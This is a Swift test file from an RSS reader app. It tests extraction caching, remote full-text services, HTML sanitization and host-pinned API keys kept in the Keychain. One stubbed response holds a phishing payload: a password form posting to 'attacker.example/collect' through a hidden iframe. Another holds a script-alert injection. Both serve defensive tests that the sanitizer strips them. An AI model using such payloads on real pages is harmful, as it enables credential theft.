//
//  ExtractionWiringTests.swift
//  PondscrollTests
//

import Testing
import Foundation
@testable import Pondscroll

/// The store's half of Chunk 8, and the rule that makes caching an extraction
/// worth doing at all: it has to survive the next sync.
@Suite("Extraction storage")
struct ExtractedHTMLStoreTests {

    private func seed(_ store: SwiftDataStore, id: String) async throws {
        try await store.upsert([
            Sample.item(id: id, title: "Original title", body: "<p>feed stub</p>")
        ])
    }

    @Test("The setter writes and clears")
    func setsAndClears() async throws {
        let store = try makeTestStore()
        let id = Sample.itemID(1)
        try await seed(store, id: id)

        try await store.setExtractedHTML("<p>full text</p>", id: id)
        #expect(try await store.article(id: id)?.extractedHTML == "<p>full text</p>")

        try await store.setExtractedHTML(nil, id: id)
        #expect(try await store.article(id: id)?.extractedHTML == nil)
    }

    /// Ids arrive in two forms across the API, and the reader holds whichever
    /// one the list handed it.
    @Test("Either id form reaches the same row")
    func acceptsEitherIDForm() async throws {
        let store = try makeTestStore()
        try await seed(store, id: Sample.itemID(7))

        try await store.setExtractedHTML("<p>full text</p>", id: Sample.decimalItemID(7))
        #expect(try await store.article(id: Sample.itemID(7))?.extractedHTML == "<p>full text</p>")
    }

    @Test("An id that isn't cached is a no-op rather than a throw")
    func unknownIDIsIgnored() async throws {
        let store = try makeTestStore()
        try await store.setExtractedHTML("<p>x</p>", id: Sample.itemID(404))
        #expect(try await store.article(id: Sample.itemID(404)) == nil)
    }

    /// The whole reason `setExtractedHTML` isn't part of `upsert`: extraction
    /// costs a page fetch and a full DOM parse, and a re-sync of the same
    /// article must not throw that away.
    @Test("An extraction survives the article being re-synced")
    func survivesAReupsert() async throws {
        let store = try makeTestStore()
        let id = Sample.itemID(1)
        try await seed(store, id: id)
        try await store.setExtractedHTML("<p>full text</p>", id: id)

        try await store.upsert([
            Sample.item(id: id, title: "Retitled by the server", body: "<p>new stub</p>")
        ])

        let article = try await store.article(id: id)
        #expect(article?.title == "Retitled by the server")
        #expect(article?.contentHTML == "<p>new stub</p>")
        #expect(article?.extractedHTML == "<p>full text</p>")
    }
}

/// Which extractors the bottom bar is allowed to offer.
@Suite("Extraction sources")
@MainActor
struct ExtractionSourceTests {

    private func extractor(
        _ settings: AppSettings,
        keys: any ServiceKeyStoring = InMemoryServiceKeyStore()
    ) -> FullTextExtractor {
        FullTextExtractor(
            library: ReadabilityLibrary(
                catalogue: FakeReadabilityCatalogue(
                    ReadabilityRelease(
                        version: "0.0.0",
                        sha256: "",
                        scriptURL: URL(string: "https://example.com/Readability.js")!
                    )
                ),
                session: StubURLProtocol.makeSession(),
                directory: URL(fileURLWithPath: NSTemporaryDirectory())
                    .appendingPathComponent("sources-\(UUID().uuidString)")
            ),
            settings: settings,
            keys: keys,
            session: StubURLProtocol.makeSession()
        )
    }

    @Test("With nothing configured, on-device is the only source")
    func localOnly() {
        #expect(extractor(makeSettings()).availableSources == [.local])
    }

    @Test("A configured, enabled service joins the list")
    func usableServiceAppears() {
        let settings = makeSettings(services: [.fiveFilters: "rss-ft.example.com"])
        #expect(extractor(settings).availableSources == [.local, .remote(.fiveFilters)])
    }

    /// `isUsable` is the rule, and it is the one place it lives: a switched-on
    /// service with no parsable URL has nothing to call.
    @Test("A service with a URL but switched off doesn't")
    func disabledServiceIsExcluded() {
        let settings = makeSettings(services: [.mercury: "mercury.example.com"])
        settings.setService(.mercury, enabled: false)
        #expect(extractor(settings).availableSources == [.local])
    }

    @Test("Order follows the enum, so the menu doesn't reshuffle itself")
    func orderIsStable() {
        let settings = makeSettings(services: [
            .mercury: "mercury.example.com",
            .fiveFilters: "rss-ft.example.com",
        ])
        #expect(extractor(settings).availableSources
            == [.local, .remote(.fiveFilters), .remote(.mercury)])
    }

    // MARK: - What a service is allowed to return

    /// `HTMLSanitizerTests` covers the filter itself; this covers that the
    /// reader is behind it. A remote service is somebody else's machine with
    /// somebody else's sanitizer settings, and its answer used to reach the
    /// reader as written.
    @Test("What a service returns is filtered before the reader sees it")
    func remoteContentIsSanitized() async throws {
        let settings = makeSettings(services: [.fiveFilters: "rss-ft.example.com"])
        StubURLProtocol.install { _ in
            .ok("""
                {"content":"<style>.reader-header{display:none!important}</style>\
                <p>The real article.</p>\
                <form action=\\"https://attacker.example/collect\\" target=\\"sink\\">\
                <input name=\\"pass\\" type=\\"password\\"></form>\
                <iframe name=\\"sink\\"></iframe>","title":"A title","author":"A byline"}
                """)
        }
        defer { StubURLProtocol.reset() }

        let article = try await extractor(settings).extract(
            from: URL(string: "https://example.com/article")!,
            using: .remote(.fiveFilters)
        )

        #expect(
            article.html
                == #"<p>The real article.</p><iframe sandbox="allow-same-origin"></iframe>"#,
            "the form is gone, and what's left of the frame is sandboxed and nameless"
        )
        // The metadata is text the reader escapes for itself, and it isn't
        // markup — the filter has no business rewriting it.
        #expect(article.title == "A title")
        #expect(article.byline == "A byline")
    }

    @Test("The key rides along only to the address it was saved for")
    func keyIsPinnedToItsHost() async throws {
        // The address is in plain `UserDefaults` and the key is in the
        // Keychain, so this is the seam the whole pin exists for: rewriting the
        // address must not redirect the secret.
        let keys = InMemoryServiceKeyStore()
        try keys.setKey("s3cret", for: .fiveFilters, host: "rss-ft.example.com")
        StubURLProtocol.install { _ in .ok(#"{"content":"<p>Body.</p>"}"#) }
        defer { StubURLProtocol.reset() }

        let configured = makeSettings(services: [.fiveFilters: "rss-ft.example.com"])
        _ = try await extractor(configured, keys: keys).extract(
            from: URL(string: "https://example.com/article")!,
            using: .remote(.fiveFilters)
        )
        #expect(StubURLProtocol.requests.last?.query?.contains("key=s3cret") == true)

        let moved = makeSettings(services: [.fiveFilters: "attacker.example"])
        _ = try await extractor(moved, keys: keys).extract(
            from: URL(string: "https://example.com/article")!,
            using: .remote(.fiveFilters)
        )
        let last = try #require(StubURLProtocol.requests.last)
        #expect(last.url.host() == "attacker.example")
        // The request still goes — the app has no opinion about the address the
        // user configured. It just doesn't carry the key.
        #expect(last.query?.contains("key=") != true)
    }

    @Test("A body that is nothing but refused markup is a failed extraction")
    func fullyRefusedContentFails() async throws {
        // Otherwise the filter turns a hostile answer into an empty reader,
        // which reads as "this article has no text" rather than as a failure.
        let settings = makeSettings(services: [.mercury: "mercury.example.com"])
        StubURLProtocol.install { _ in
            .ok(#"{"content":"<script>alert(1)</script>","title":"A title"}"#)
        }
        defer { StubURLProtocol.reset() }

        await #expect(throws: ExtractionError.noArticleFound) {
            try await extractor(settings).extract(
                from: URL(string: "https://example.com/article")!,
                using: .remote(.mercury)
            )
        }
    }

    @Test("With nothing chosen, the default source is on-device")
    func defaultSourceIsLocal() {
        #expect(extractor(makeSettings()).defaultSource == .local)
    }

    @Test("A chosen service that's usable is the default source")
    func chosenServiceIsTheDefault() {
        let settings = makeSettings(services: [.fiveFilters: "rss-ft.example.com"])
        settings.defaultExtractionSource = .remote(.fiveFilters)
        #expect(extractor(settings).defaultSource == .remote(.fiveFilters))
    }

    /// Switching a service off must not make the bottom bar's plain tap throw
    /// `serviceUnavailable` every time. The setting itself is left alone, so the
    /// choice comes back with the service.
    @Test("A default whose service is switched off falls back to on-device")
    func unusableDefaultFallsBackToLocal() {
        let settings = makeSettings(services: [.mercury: "mercury.example.com"])
        settings.defaultExtractionSource = .remote(.mercury)
        settings.setService(.mercury, enabled: false)

        #expect(extractor(settings).defaultSource == .local)
        #expect(settings.defaultExtractionSource == .remote(.mercury))
    }

    /// Settings can be open beside the reader on iPad and Mac, so a service can
    /// vanish between the menu appearing and the tap landing.
    @Test("Choosing a service that's since been cleared fails readably")
    func unconfiguredServiceIsRefused() async throws {
        let extractor = extractor(makeSettings())
        await #expect(throws: ExtractionError.serviceUnavailable(FullTextService.mercury.displayName)) {
            try await extractor.extract(
                from: URL(string: "https://example.com/a")!,
                using: .remote(.mercury)
            )
        }
    }
}

/// Where a service API key goes, and — more to the point — where it doesn't.
@Suite("Service API keys")
struct ServiceKeyStoreTests {

    /// A per-run service string, so a failed run can't leave an item behind that
    /// the next one reads.
    ///
    /// **The isolation that buys is also a leak**, and every test here has to
    /// pair it with `clear(_:)`. The service name is never reused, so anything
    /// left under it is unreachable litter in the login keychain rather than
    /// state a later run would trip over — which is why it went unnoticed until
    /// a `dump-keychain` after Chunk 10 found eleven of them, one per run that
    /// had reached `perService`.
    /// The address these tests pin against. Any host will do — what matters is
    /// that the same one is used to save and to read back.
    private static let host = "ftr.example.com"

    private func store() -> KeychainServiceKeyStore {
        KeychainServiceKeyStore(service: "ca.fizi.Pondscroll.tests.\(UUID().uuidString)")
    }

    /// Removes every service's key, not just the one a test wrote. A test that
    /// clears only what it set stops being self-cleaning the moment someone
    /// adds a line to it.
    private func clear(_ store: KeychainServiceKeyStore) {
        for service in FullTextService.allCases {
            try? store.setKey(nil, for: service, host: nil)
        }
    }

    @Test("A key round-trips through the Keychain")
    func roundTrips() throws {
        let store = store()
        defer { clear(store) }
        #expect(!store.hasKey(for: .fiveFilters))

        try store.setKey("s3cret", for: .fiveFilters, host: Self.host)
        #expect(store.hasKey(for: .fiveFilters))
        #expect(store.key(for: .fiveFilters, host: Self.host) == "s3cret")

        try store.setKey("rotated", for: .fiveFilters, host: Self.host)
        #expect(store.key(for: .fiveFilters, host: Self.host) == "rotated")

        try store.setKey(nil, for: .fiveFilters, host: Self.host)
        #expect(!store.hasKey(for: .fiveFilters))
        #expect(store.key(for: .fiveFilters, host: Self.host) == nil)
    }

    @Test("A key is not handed to a host it wasn't saved for")
    func refusesOtherHost() throws {
        // The whole point: the address lives in plain `UserDefaults`, so a
        // local process can move it. Moving it must not move the key.
        let store = store()
        defer { clear(store) }
        try store.setKey("s3cret", for: .fiveFilters, host: Self.host)

        #expect(store.key(for: .fiveFilters, host: "attacker.example") == nil)
        #expect(store.key(for: .fiveFilters, host: Self.host) == "s3cret")
        // Still stored, and Settings can still say where it goes — refusing a
        // destination is not the same as losing the key.
        #expect(store.hasKey(for: .fiveFilters))
        #expect(store.pinnedHost(for: .fiveFilters) == Self.host)
    }

    @Test("Rotating a key does not carry the old host's pin")
    func rotationRepins() throws {
        let store = store()
        defer { clear(store) }
        try store.setKey("s3cret", for: .fiveFilters, host: Self.host)
        try store.setKey("rotated", for: .fiveFilters, host: "new.example")

        #expect(store.key(for: .fiveFilters, host: Self.host) == nil)
        #expect(store.key(for: .fiveFilters, host: "new.example") == "rotated")
    }

    @Test("An unpinned key adopts the first host it is used with")
    func unpinnedAdoptsFirstHost() throws {
        // The migration path for the one key that predates pinning: there is
        // nowhere trustworthy to migrate it from, so it commits on first use.
        let store = store()
        defer { clear(store) }
        try store.setKey("s3cret", for: .fiveFilters, host: nil)
        #expect(store.pinnedHost(for: .fiveFilters) == nil)

        #expect(store.key(for: .fiveFilters, host: Self.host) == "s3cret")

        #expect(store.pinnedHost(for: .fiveFilters) == Self.host)
        #expect(store.key(for: .fiveFilters, host: "attacker.example") == nil)
    }

    @Test("A host is the address's host and port, not its path or case", arguments: [
        ("https://ftr.example.com/extract", "ftr.example.com"),
        ("https://FTR.Example.COM/", "ftr.example.com"),
        ("https://ftr.example.com:8443/ftr", "ftr.example.com:8443"),
    ])
    func hostNormalisation(_ address: String, _ expected: String) {
        // Path is deliberately absent: a deployment that moves from /ftr to
        // /extract is the same operator, and re-entering the key for that would
        // be noise rather than safety.
        #expect(ServiceKeyHost.of(URL(string: address)) == expected)
    }

    @Test("An empty string removes the key rather than storing one")
    func emptyClears() throws {
        let store = store()
        defer { clear(store) }
        try store.setKey("s3cret", for: .fiveFilters, host: Self.host)
        try store.setKey("   ", for: .fiveFilters, host: Self.host)
        #expect(!store.hasKey(for: .fiveFilters))
    }

    @Test("Keys are per service and don't bleed across")
    func perService() throws {
        let store = store()
        // This is the one that leaked: it writes a key and, before Chunk 10,
        // never took it back out.
        defer { clear(store) }
        try store.setKey("one", for: .fiveFilters, host: Self.host)
        #expect(store.key(for: .mercury, host: Self.host) == nil)
        #expect(!store.hasKey(for: .mercury))
    }

    /// Chunk 7 verified four ways that nothing credential-shaped reaches the
    /// key-value store. A service key is a credential by the same argument, and
    /// `Key.synced` is the complete list of what the mirror carries — so this
    /// pins that no key of any kind was added to it.
    @Test("No service key is a settings key")
    @MainActor
    func keysAreNotSettings() throws {
        let recorded = FakeKeyValueStore()
        let settings = AppSettings(
            storage: KeyValueSettingsStore(store: recorded),
            cloud: nil
        )
        settings.setServiceURL("rss-ft.example.com", for: .fiveFilters)
        settings.setService(.fiveFilters, enabled: true)

        let secrets = ["password", "passwd", "credential", "token", "auth", "secret", "key"]
        for written in recorded.writtenKeys {
            // "key" would match `.serviceURL`'s own name in a naive check, so
            // the assertion is on the *last* path component, which is where a
            // credential field would show up.
            let leaf = written.split(separator: ".").last.map(String.init) ?? written
            #expect(!secrets.contains(leaf.lowercased()))
        }
        #expect(AppSettings.Key.synced.allSatisfy { key in
            !secrets.contains(key.split(separator: ".").last.map(String.init)?.lowercased() ?? "")
        })
    }
}
